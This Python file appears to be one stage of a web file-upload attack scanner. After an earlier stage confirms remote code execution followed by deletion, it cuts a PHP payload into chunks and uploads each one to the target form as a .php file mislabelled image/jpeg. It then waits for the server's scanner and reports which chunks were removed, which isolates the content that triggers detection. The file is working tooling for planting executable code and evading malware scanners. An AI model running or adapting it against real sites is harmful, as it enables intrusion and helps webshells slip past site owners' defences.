# stages/s11_bisect.py
import os
import re
import time
import random
import string
from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay
from stages.s6_control import locate_stored_file, snapshot_files, listing_pages


def build_chunks(ctx: ScanContext, max_parts=8):
    """P6-5: potong payload asli user menjadi <= max_parts potongan."""
    src = b""
    if ctx.local_file_path and os.path.exists(ctx.local_file_path):
        with open(ctx.local_file_path, "rb") as f:
            src = f.read()
    if not src:
        src = b'<?php echo 7*191; // PAYLOAD-DEFAULT'
        src = src + b"A" * max(0, 4096 - len(src))      # P7-9: default 4 KB

    size = max(1, (len(src) + max_parts - 1) // max_parts)
    parts = [src[i:i + size] for i in range(0, len(src), size)][:max_parts]

    return [p + f"\n// CHUNK{i}\n".encode() for i, p in enumerate(parts)]


class S11Bisect(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 11 - Bisect Konten"

    def can_run(self, ctx: ScanContext) -> bool:
        return (
            not ctx.aborted
            and ctx.verdict == "RCE_THEN_DELETED"
            and ctx.active_form is not None
        )

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Bisect potongan payload...")

        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}
        base = str(ctx.target.base_url).rstrip("/")

        chunks = build_chunks(ctx)
        pages = listing_pages(ctx, form)                      # P7-9: baseline
        print(f"      -> {len(chunks)} potongan dari payload asli")

        token = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        uploaded = []

        for idx, chunk in enumerate(chunks):
            fname = f"bx{idx}_{token}.php"
            polite_delay(0.2, 0.5)
            files = {field_name: (fname, chunk, "image/jpeg")}
            try:
                before = snapshot_files(ctx, pages)            # P7-9: diff per chunk
                res = ctx.client.post(action_url, files=files, data=data_fields, headers=ajax_headers)
                record_status(ctx, res.status_code)
                # chunk bx*.php dieksekusi server -> strict=False (keberadaan)
                url, stored = locate_stored_file(
                    ctx, res, fname, chunk,
                    action_url=action_url, strict=False,
                    before_snapshot=before, pages=pages,
                )
                if not url:
                    print(f"      [!] Chunk {idx} tidak tersimpan saat upload")
                uploaded.append((idx, stored or fname, url, chunk))
            except Exception as e:
                print(f"      [!] Error upload chunk {idx}: {e}")

        wait = int(os.environ.get("BISECT_WAIT", "90"))
        print(f"      [~] Menunggu {wait}s untuk siklus scanner...")
        time.sleep(wait)

        missing = []
        snippets = {}
        for idx, fname, url, chunk in uploaded:
            if not url:
                continue
            try:
                vr = ctx.client.get(url)
                if vr.status_code in (404, 410) or len(vr.content) == 0:
                    missing.append(idx)
                    snippets[idx] = chunk[:80].decode("utf-8", errors="ignore")
                    print(f"      [!] Chunk {idx} HILANG ({fname})")
            except Exception:
                pass

        ctx.phpinfo["bisect"] = {
            "missing_indices": missing,
            "snippets": snippets,
            "total_chunks": len(chunks),
        }
        if missing:
            ctx.evidence.append(f"Bisect: chunk hilang {missing}")
            print(f"      [v] Potongan hilang: {missing} — periksa snippet di report")